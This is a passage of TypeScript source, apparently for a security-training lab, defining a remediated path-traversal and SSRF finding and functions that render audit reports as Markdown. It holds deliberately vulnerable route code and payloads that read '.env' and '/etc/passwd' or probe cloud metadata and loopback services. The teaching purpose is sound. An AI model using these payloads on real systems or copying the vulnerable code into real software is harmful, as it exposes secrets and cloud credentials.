          description: 'Special token keyword resolved by the lab to a genuine HMAC-SHA256 server token.',
          value: '__ISSUE_VALID_SERVER_TOKEN__',
        },
      ],
    },
  },
  {
    id: 'VULN-06',
    number: '06',
    slug: 'path-traversal-and-ssrf',
    docPath: 'docs/vulnerabilities/06-path-traversal-and-ssrf.md',
    title: 'Path Traversal in Invoice Export & SSRF in Webhook Preview',
    shortTitle: 'Path Traversal & SSRF',
    severity: 'Medium',
    cvssScore: '7.5',
    cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N',
    owasp: 'OWASP A10:2021 — SSRF & A01 Path Traversal',
    cwe: 'CWE-22 / CWE-918',
    status: 'Remediated',
    endpoint: '/api/v1/exports & /api/v1/webhooks/test',
    method: 'POST',
    affectedFile: 'vulnerable-app/routes.vulnerable.ts',
    remediatedFile: 'server/security.ts',
    summary:
      'Invoice PDF export joined user-supplied filenames directly onto the exports directory without confinement, and the webhook tester permitted outbound requests to internal cloud metadata and loopback IPs.',
    whatWasBroken: {
      overview:
        'Two server-side boundary checks were missing: (1) the PDF export downloader passed `req.query.file` directly to `path.join(EXPORTS_DIR, file)`, allowing `../` traversal sequences; (2) the webhook connectivity tester accepted arbitrary URLs including `http://169.254.169.254` and `http://127.0.0.1`.',
      rootCause:
        'Lack of canonical path boundary verification (`path.resolve` + trailing `path.sep` check) on file reads, and missing protocol/IP-range allowlisting on server-initiated outbound HTTP requests.',
      filePath: 'vulnerable-app/routes.vulnerable.ts',
      vulnerableCode: `// BEFORE: Unconfined path.join and unvalidated outbound webhook URL
app.get('/api/v1/exports', requireAuth, (req, res) => {
  const filePath = path.join(EXPORTS_DIR, String(req.query.file));
  // "../../.env" escapes EXPORTS_DIR and leaks environment secrets!
  return res.sendFile(filePath);
});

app.post('/api/v1/webhooks/test', requireAuth, async (req, res) => {
  // Allows http://169.254.169.254/latest/meta-data/ or http://127.0.0.1:5432
  const upstream = await fetch(req.body.webhookUrl);
  res.json({ status: upstream.status, preview: await upstream.text() });
});`,
    },
    whyItMattered: {
      impactSummary:
        'Attackers could read sensitive server files (`.env`, application config) via directory traversal or pivot into internal cloud metadata services (`169.254.169.254`) to harvest IAM instance credentials.',
      attackScenario:
        'An authenticated user passes `../../.env` to `/api/v1/exports` to read server configuration, or sends `http://169.254.169.254/latest/meta-data/iam/security-credentials/` to `/api/v1/webhooks/test`.',
      businessRisk: [
        'Exposure of server-side API keys, database connection strings, and signing secrets.',
        'Cloud infrastructure lateral movement via metadata service SSRF.',
        'Internal network port scanning and access to unauthenticated private microservices.',
      ],
    },
    whatWasChanged: {
      overview:
        'Enforced strict filename regex allowlisting (`^[a-zA-Z0-9_-]+\\.pdf$`) combined with `path.resolve` trailing `path.sep` directory confinement, and implemented strict URL parsing blocking non-HTTPS schemes, localhost, loopback, link-local metadata, and RFC 1918 private networks.',
      controlsAdded: [
        'Strict allowlist regex (`^[a-zA-Z0-9_-]+\\.pdf$`) eliminating `..`, `/`, `\\`, and null bytes.',
        'Canonical `path.resolve(EXPORTS_DIR, filename)` verified with `resolved.startsWith(baseDir + path.sep)`.',
        'Webhook URL parser requiring `https:` and blocking `localhost`, `127.0.0.0/8`, `169.254.0.0/16`, `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, and IPv6 loopback/ULA.',
      ],
      filePath: 'server/security.ts',
      remediatedCode: `// AFTER: Canonical path confinement + strict HTTPS SSRF host guard
export function validateSafeFilename(input: string, baseDir: string): string | null {
  if (!/^[a-zA-Z0-9_-]+\\.pdf$/.test(input)) return null;
  const resolvedBase = path.resolve(baseDir);
  const resolvedTarget = path.resolve(resolvedBase, input);
  if (!resolvedTarget.startsWith(resolvedBase + path.sep)) return null;
  return resolvedTarget;
}

export function validateSafeWebhookUrl(rawUrl: string): { ok: boolean; reason?: string } {
  const parsed = new URL(rawUrl);
  if (parsed.protocol !== 'https:') {
    return { ok: false, reason: 'Only https:// webhook destinations are permitted.' };
  }
  if (isBlockedInternalHost(parsed.hostname)) {
    return { ok: false, reason: 'Blocked loopback, link-local, or private network host.' };
  }
  return { ok: true };
}`,
    },
    evidence: {
      beforeRequest: `POST /api/v1/exports-and-webhook-check HTTP/1.1
Host: vanguard-ledger.local
Content-Type: application/json

{
  "file": "../../.env",
  "webhookUrl": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
}`,
      beforeResponse: `HTTP/1.1 200 OK
Content-Type: application/json

{
  "mode": "vulnerable",
  "resolvedPath": "/srv/vanguard/.env (ESCAPED /srv/vanguard/exports/)",
  "simulatedFilePreview": "SESSION_SECRET=sandbox_example_secret_do_not_use\\nDATABASE_URL=postgres://...",
  "webhookTarget": "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
  "ssrfReachedInternalMetadata": true
}`,
      beforeAnnotation:
        'Exploit succeeded in isolated sandbox: Path escaped exports/ directory and webhook validator permitted cloud metadata IP.',
      afterRequest: `POST /api/v1/exports-and-webhook-check HTTP/1.1
Host: vanguard-ledger.local
Content-Type: application/json

{
  "file": "../../.env",
  "webhookUrl": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
}`,
      afterResponse: `HTTP/1.1 400 Bad Request
Content-Type: application/json

{
  "mode": "remediated",
  "fileCheck": { "allowed": false, "reason": "Blocked: filename failed allowlist and canonical directory confinement." },
  "webhookCheck": { "allowed": false, "reason": "Blocked: Only https:// URLs are permitted and internal/metadata hosts are denied." }
}`,
      afterAnnotation:
        'Remediated: Both directory traversal and internal metadata SSRF attempts were blocked before any I/O occurred.',
    },
    labConfig: {
      inputLabel: 'Export Filename (?file=)',
      inputPlaceholder: '../../.env',
      defaultPayload: '../../.env',
      secondaryLabel: 'Webhook Destination URL',
      secondaryPlaceholder: 'https://hooks.acme.test/billing',
      secondaryDefault: 'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
      presets: [
        {
          label: 'Dot-Env Traversal + Cloud Metadata SSRF',
          description: 'Attempts to escape exports/ to read .env and probe AWS/GCP metadata IP.',
          value: '../../.env',
          secondaryValue: 'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
        },
        {
          label: 'Localhost Admin Port Probe',
          description: 'Attempts ../etc/passwd traversal and probes internal loopback service.',
          value: '../../../etc/passwd',
          secondaryValue: 'http://127.0.0.1:5432/admin',
        },
        {
          label: 'Valid PDF Export + HTTPS Webhook',
          description: 'Legitimate allowlisted PDF export and public HTTPS webhook URL.',
          value: 'INV-1003.pdf',
          secondaryValue: 'https://hooks.acme.test/vanguard-events',
        },
      ],
    },
  },
];

export function generateVulnerabilityMarkdown(v: VulnerabilityFinding): string {
  return `# ${v.id}: ${v.title}

- **Severity:** ${v.severity} (CVSS ${v.cvssScore})
- **CVSS Vector:** \`${v.cvssVector}\`
- **Category:** ${v.owasp} (${v.cwe})
- **Endpoint:** \`${v.method} ${v.endpoint}\`
- **Status:** ${v.status}

---

## 1. What Was Broken

${v.whatWasBroken.overview}

**Root Cause:** ${v.whatWasBroken.rootCause}

**Affected File:** \`${v.whatWasBroken.filePath}\`

\`\`\`typescript
${v.whatWasBroken.vulnerableCode}
\`\`\`

---

## 2. Why It Mattered

${v.whyItMattered.impactSummary}

**Attack Scenario:** ${v.whyItMattered.attackScenario}

**Business & Security Risk:**
${v.whyItMattered.businessRisk.map((item) => `- ${item}`).join('\n')}

---

## 3. What Was Changed

${v.whatWasChanged.overview}

**Key Controls Implemented:**
${v.whatWasChanged.controlsAdded.map((item) => `- ${item}`).join('\n')}

**Remediated File:** \`${v.whatWasChanged.filePath}\`

\`\`\`typescript
${v.whatWasChanged.remediatedCode}
\`\`\`

---

## 4. Before / After Evidence

### Before Remediation (Exploitable)

> ${v.evidence.beforeAnnotation}

**Request:**
\`\`\`http
${v.evidence.beforeRequest}
\`\`\`

**Response:**
\`\`\`http
${v.evidence.beforeResponse}
\`\`\`

### After Remediation (Verified Blocked)

> ${v.evidence.afterAnnotation}

**Request:**
\`\`\`http
${v.evidence.afterRequest}
\`\`\`

**Response:**
\`\`\`http
${v.evidence.afterResponse}
\`\`\`
`;
}

export function generateFullAuditBundleMarkdown(): string {
  const header = `# Vanguard Ledger — Full Web Application Security Audit Report

- **Target Application:** ${AUDIT_METADATA.targetApp} (${AUDIT_METADATA.targetVersion})
- **Audit Date:** ${AUDIT_METADATA.auditDate}
- **Technology Stack:** ${AUDIT_METADATA.stack}
- **Total Findings:** ${VULNERABILITY_FINDINGS.length} (${VULNERABILITY_FINDINGS.filter((v) => v.severity === 'Critical').length} Critical, ${VULNERABILITY_FINDINGS.filter((v) => v.severity === 'High').length} High, ${VULNERABILITY_FINDINGS.filter((v) => v.severity === 'Medium').length} Medium)
- **Remediation Rate:** 100% (6 / 6 verified remediated)

## Executive Findings Matrix

| ID | Vulnerability | Severity | CVSS | OWASP Category | Status |
| :--- | :--- | :--- | :---: | :--- | :--- |
${VULNERABILITY_FINDINGS.map(
  (v) => `| ${v.id} | ${v.title} | ${v.severity} | ${v.cvssScore} | ${v.owasp} | ${v.status} |`,
).join('\n')}

---

`;

  return header + VULNERABILITY_FINDINGS.map(generateVulnerabilityMarkdown).join('\n\n---\n\n');
}
